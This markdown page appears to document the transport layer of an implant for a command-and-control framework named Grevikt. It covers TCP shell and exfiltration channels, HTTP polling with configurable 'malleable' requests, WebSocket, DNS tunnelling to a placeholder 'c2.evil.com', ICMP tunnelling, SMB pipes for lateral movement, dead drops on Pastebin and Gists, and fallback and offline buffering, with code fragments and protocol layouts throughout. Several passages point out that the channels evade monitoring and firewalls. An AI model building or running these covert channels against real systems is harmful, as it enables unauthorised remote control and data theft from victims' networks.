---
tags: [grevikt, implant, transport]
---

# Implant Transports

The transport layer handles the connection between implant and C2 server. Transports are compiled-in at build time; multiple fallback transports can be specified.

See also: [[listeners]] for the server-side handler for each transport.

---

## Transport Selection

```c
// main.c.j2 (simplified)
const char* primary = "{{ config.transport }}";
// Try primary, then each fallback in order
connect_transport(primary);
```

Fallback transports: if primary fails to connect after N retries, try the next in `config.fallback_transports`.

---

## TCP (default)

**Files**: embedded in `main.c.j2` + `c2_exfil.c.j2`

Two connections:
1. **Shell channel** (port `c2_port`, default 4444): bidirectional PTY/command I/O
2. **Exfil channel** (port `c2_exfil_port`, default 4445): file/data exfil, frame protocol

Both are SEAL-encrypted (RSA-2048 key exchange → AES-256-CTR stream).

```c
int sock_shell = connect_tcp("{{ config.c2_host }}", {{ config.c2_port }});
int sock_exfil = connect_tcp("{{ config.c2_host }}", {{ config.c2_exfil_port }});
```

---

## HTTP

**Config fields**: `c2_host`, `http_port`, `http_auth_token`

Implant acts as an HTTP client, polling the server:

```c
// Poll for commands:
GET /api/config/{session_id}
Authorization: Bearer {http_auth_token}

// Send results/exfil:
POST /api/report
Content-Type: application/octet-stream
Authorization: Bearer {http_auth_token}

// Shell I/O:
POST /api/c2/shell/input  ← keystrokes to shell
GET  /api/c2/shell/output ← output from shell
```

**Malleable HTTP**: URIs and headers are configurable at build time:
- `malleable_poll_uri` — default `/api/config/{sid}`
- `malleable_exfil_uri` — default `/api/report`
- `malleable_poll_headers` — extra headers on poll requests
- `malleable_exfil_headers` — extra headers on exfil requests
- `malleable_exfil_transform` — how to encode the body (`none`, `base64`, `json`)
- `malleable_server_transform` — how server responds

HTTP sessions are considered inactive after 30s without check-in (`HTTP_ACTIVE_THRESHOLD`).

---

## WebSocket (`transport_ws`)

**Files**: `transport_ws.{c,h}.j2`  
**Config**: `ws_port` (default 8765)

```c
// Upgrade HTTP → WebSocket
GET /ws/implant HTTP/1.1
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: ...
Authorization: Bearer {http_auth_token}
```

After handshake, uses same frame-based protocol as TCP exfil channel but over the WebSocket binary frame type.

Advantage over TCP: passes through HTTP-aware proxies and firewalls.

---

## DNS (`transport_dns`)

**Files**: `transport_dns.{c,h}.j2`  
**Config**: `dns_domain` (e.g., `c2.evil.com`), `dns_server` (optional override)

Commands encoded as DNS TXT record queries:
```
{session_id}.cmd.{dns_domain}   → TXT record: "{command}"
```

Exfil data encoded as base32 in DNS subdomains:
```
{base32_chunk}.data.{dns_domain}  → A record ACK
```

The server-side DNS listener (`listeners_dns.py`) handles these queries.

Rate-limited by DNS TTL and query frequency. Very slow (few KB/s) but bypasses most network monitoring.

---

## ICMP (`transport_icmp`)

**Files**: `transport_icmp.{c,h}.j2`

Commands and exfil data tunneled in ICMP Echo Request/Reply payload:

```c
// ICMP packet structure:
// [4 bytes session_id] [4 bytes seq] [2 bytes flags] [data...]
```

Requires raw socket privileges:
- Windows: administrator
- Linux: `CAP_NET_RAW` or root

Server (`listeners_icmp.py`) uses raw socket to capture ICMP packets.

---

## SMB (`transport_smb`)

**Files**: `transport_smb.{c,h}.j2`  
**Config**: `smb_host`, `smb_pipe` (default `grvt`)

Communicates over a Windows Named Pipe:

```c
// Implant connects to:
\\{smb_host}\pipe\{smb_pipe}
```

The server (`listeners_smb.py`) creates the named pipe server and proxies to the main C2 logic.

Use case: lateral movement within a network where a Grevikt node is accessible via SMB.

---

## Dead Drop (`transport_deaddrop`)

**Files**: `transport_deaddrop.{c,h}.j2`  
**Config**: `deaddrop_url`, `deaddrop_key`

Uses a cloud service (Pastebin, GitHub Gists, cloud storage) as a command relay:

```
Operator → write command to URL (AES encrypted with deaddrop_key)
Implant → GET deaddrop_url → decrypt → execute command
Implant → write result to output URL
Operator → read result URL
```

No direct network connection to C2. Command round-trip latency: polling interval.

The `deaddrop_key` is a 32-byte AES-256-CBC key embedded in the implant. The `listeners_deaddrop.py` server component manages the dead-drop storage.

---

## Fallback Transport Example

```json
{
  "transport": "tcp",
  "fallback_transports": [
    {"type": "http", "host": "cdn.example.com", "http_port": 443},
    {"type": "dns", "dns_domain": "updates.example.com"},
    {"type": "deaddrop", "dd_url": "https://pastebin.com/raw/...", "dd_key": "abc..."}
  ]
}
```

The implant tries TCP first; if it can't connect after 3 attempts, tries HTTPS; if that fails, falls back to DNS, then dead-drop.

---

## Offline Buffer Mode

When `offline_buffer.enabled = true` and all transports fail:

1. Commands are queued to a local file (`offline_buffer.path_windows` / `path_linux`)
2. Exfil data is stored locally (up to `max_mb` MB)
3. When connectivity is restored, buffered data is sent first, then normal operation resumes
